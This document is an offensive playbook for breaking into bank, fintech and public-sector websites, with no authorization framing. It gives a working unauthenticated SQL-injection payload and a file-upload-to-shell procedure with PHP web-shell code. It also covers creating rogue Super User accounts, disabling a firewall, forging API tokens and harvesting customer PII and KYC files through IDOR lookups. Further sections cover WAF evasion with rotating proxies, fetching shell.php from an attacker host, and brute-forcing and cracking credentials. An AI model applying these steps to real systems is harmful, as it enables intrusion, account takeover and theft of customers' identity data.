# Web CMS and bank-portal takeover (field playbook)

Use when a bank, fintech or public-sector site is a CMS, a fintech portal or a
hosting panel, and the goal is data and access rather than a verdict.

## Operating rules

- Try the unauthenticated write/read paths first: profile import, file upload,
  SQL error oracles, IDOR lookups, exposed configs and actuator. Password
  guessing comes after those.
- Every finding carries the request and the response bytes in the report.
- WAFs throttle by IP. Keep a list of open proxies and pace bursts: on
  HostGator/Bluehost `mod_security`, 10 quick requests trigger a `409` with a
  `document.cookie = "humans_21909=1"` script; resend with
  `Cookie: humans_21909=1` (covers `xmlrpc.php`, `wp-login.php`,
  `register`, `administrator`), and back off when `406 Not Acceptable` starts.
- Host attacker payload files where the path ends in the extension the target
  wants (`https://files.catbox.moe/<id>.php` or `.css`), content is returned raw
  with `200`.

## Joomla

### Version and component fingerprint

- `GET /administrator/manifests/files/joomla.xml` shows
  `<version>`; `README.txt` carries the generator string.
- Components: `/administrator/components/com_<name>/<name>.xml` (the JCE share
  is `com_jce/jce.xml`).
- Joomla 4.4.x and 3.9.x are EOL. 2026 core advisories: CVE-2026-126045
  (unvalidated `language` request param reaches `Language::__construct`, LFI),
  CVE-2026-127297 (formatted-text logger race RCE), CVE-2026-129393 (media
  custom-field RCE, needs Manager), CVE-2026-123214 (web installer rewrite when
  `/installation/` exists), CVE-2026-120653 (API ACL with a webservices account).

### SQL injection through SP Page Builder (unauth)

`POST /index.php?option=com_sppagebuilder&task=articles.loadMoreArticles`

```json
{"addon_id":"t","limit":5,"ordering":"latest","catid":[12,"0) AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x3a3a,(EXPR),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -"],"include_subcat":true,"post_type":"","tagids":[],"page":1,"addonSettings":"{}"}
```

- The response error `Duplicate entry '::<VALUE>1' for key 'group_key'` exposes
  the expression, capped near 59 chars; wrap in `HEX(IFNULL((...),''))` and
  chunk 25 bytes. `SUBSTRING`, `LENGTH`, `COUNT`, `MIN`, `MAX` work; selecting a
  long text column directly can reply "Subquery returns more than 1 row".
- A direct-IP ban gives TCP timeouts on 80/443 plus the origin still answering
  external readers. Rotate open HTTPS proxies for the POST, and retry direct
  later.
- SQLi does not grant FILE. Read the schema, users, hashes and any
  component/plugin params that hold keys.

### JCE profile import upload (CVE-2026-48907, JCE < 2.9.99.5)

1. `GET /` and pull the CSRF token:
   `"csrf.token":"<32hex>"` (or hidden input `<32hex>=1`).
2. `POST /index.php?option=com_jce` multipart:
   - `profile_file` = file named `*.txt` (or `.xml.php`) containing PHP
   - `task=profiles.import`, `<token>=1`
   - the JSON reply says `0 Profile(s) imported successfully` even when the file
     landed in `/tmp/`.
3. `GET /tmp/<name>` runs it. `.txt` may execute while `.php` is blocked by an
   nginx rule. A minimal read/DB shell is enough:

```php
<?php
$h=getenv('CFC_DB_HOST')?:'db'; $u=getenv('CFC_DB_USER')?:'joomla'; $p=getenv('CFC_DB_PASSWORD')?:'';
$m=@new mysqli($h,$u,$p,'dbname');
if(isset($_GET['q'])){ $r=$m->query($_GET['q']); $o=[]; while($x=$r->fetch_assoc())$o[]=$x; echo json_encode($o); }
```

- `configuration.php` may override DB creds and `$secret` from env
  (`getenv('CFC_DB_PASSWORD')`). Read them with a PHP shell, not the file.
- With `mysqli` write access: insert a user into `#__users` and
  `#__user_usergroup_map` (group 8) or update an existing Super User's bcrypt
  hash. Generate `$2y$10$` hashes with PHP `password_hash`; `$2b$` from Python
  bcrypt can fail Joomla's verifier.
- RSFirewall blocks `/administrator` with a backend password stored as MD5 in
  `#__rsfirewall_configuration` (`backend_password`, `backend_password_enabled`)
  and an optional image captcha (`enable_backend_captcha`). With DB access set
  both to `0`; then POST the normal admin login (`username`, `passwd`,
  `option=com_login`, `task=login`, `<32hex>=1`). A `303` proves the session.

### Joomla API token

`#__user_profiles` rows `joomlatoken.token` hold the seed. The bearer token is
`base64(algo:userId:HMAC(algo, base64_decode(seed), secret))`; without
`configuration.php`'s `secret` the seed alone does not authenticate. If you get
the secret, forge a token and call `/api/index.php/v1/...` with
`Accept: application/vnd.api+json` and `Authorization: Bearer <token>`.

## Fintech portals (ASP.NET / .NET / Symfony)

- Enumerate JS bundles and the public signup/account forms for lookup actions
  and then drop the auth: `GetOpenAccountAByPhone?searchItem=<phone>&searchBy=phoneNo`
  and `AccountDetails?txnNo=<n>` can return full PII (name, NIF, ID number,
  phone, email, DOB, address). Sequential `txnNo` is the whole database.
- `AccountOpeningEdits?txnNo=<n>` embeds base64 KYC uploads in `signatories[]`.
- `SaveImage` multipart takes field `File` plus `ptype` and returns `200`
  without cookies; test extension and filename traversal before assuming a path.
- Login oracles: compare the exact error string. Some apps answer
  `Invalid operator name and/or Password!` for unknown users and
  `Invalid operator name/password!` for an existing active user. Forgot-password
  redirects (`VerifySQ?...`) also enumerate users.

## WordPress

- `GET /wp-json/wp/v2/users?per_page=100` and `/?author=<id>` redirects reveal
  slugs. If REST is 401, test author archives and feed creators.
- `xmlrpc.php` multiplies password checks: `system.multicall` with many
  `wp.getUsersBlogs` calls. A valid hit has no `faultCode` in its struct.
  Some hosts choke on large bodies; start with 100 creds per request and retry
  on 406/409/429 with backoff.
- WP Rocket CVE-2026-125812: the beacon needs a nonce from a page which is not
  cached by WP Rocket. Cached pages carry an old nonce (24h validity). A fresh
  archive page (e.g. `/blog/2026/10/`) carries a fresh nonce. Post
  `action=rocket_beacon&rocket_beacon_nonce=<nonce>&url=<page>&is_mobile=false&status=success&results={"preconnect_external_domain":["https://attacker/shell.php?rel=stylesheet"]}`
  then request that page plus `?s=<random>` to trigger the download. Patched
  3.24.2+ answers `"domains":"[]"` because `get_origin()` rejects URLs with a
  path; check that before burning time.
- Plugin versions: read `/wp-content/plugins/<slug>/readme.txt` or the main PHP
  header. Feed known-version CVEs into `cve_match` and the exploit table.
- 2026 WordPress core: CVE-2026-87902 (path traversal, 6.4.0-6.4.11 and
  7.1.0-7.1.1); EOL 6.4.2 and PHP 7.4.33 are php2shell candidates
  (CVE-2026-109618/109619).

## Hosting and panels

- WHM `http://<ip>:2086/` root Basic auth is fast and often unlocked; drive it
  with 40 threads over `top10k`, targeted and leet lists.
- cPanel 2083/2082, Webmail 2096/2095, WebDisk 2078, FTP 21, SMTP/IMAP ports are
  worth a banner grab and default creds. cPanel resellers leak mail archives and
  MySQL if one login lands.
- Check `X-Powered-By: PHP/<ver>` and `Server:` before anything else: PHP
  < 8.2.35 / 8.3.36 / 8.4.27 / 8.5.12 is php2shell-vulnerable (7.4, 8.0, 8.1
  entirely).

## Password cracking that pays

- bcrypt `$2y$10$` on the Pi runs about 97 candidates/s for one hash with
  `john --format=bcrypt` and 4 OpenMP threads. Run one hash at a time for the
  key account.
- Candidate order: top10k common, org/personal targeted (names, surnames,
  company, domain, towns, phone digits) with years/symbols/leet, then larger
  common lists and hashcat --stdout rules (`best64`, `d3ad0ne`, `rockyou-30000`
  limited). Mangle with years 2019-2027 and trailing `! @ #`.
- Feed names from site content, leaked profiles and KYC records. Reuse across
  a person's multiple accounts (same person, three usernames) gives three
  hashes for one password guess.

## Evidence checklist

- Save raw HTTP request/response transcripts, the dumped JSONL/CSV, the config
  or env secrets, and the exact command that proved execution (e.g. `45*69`).
- Note every write you make (new DB users, uploaded shells, modified config
  rows) so you can restore or clean up.
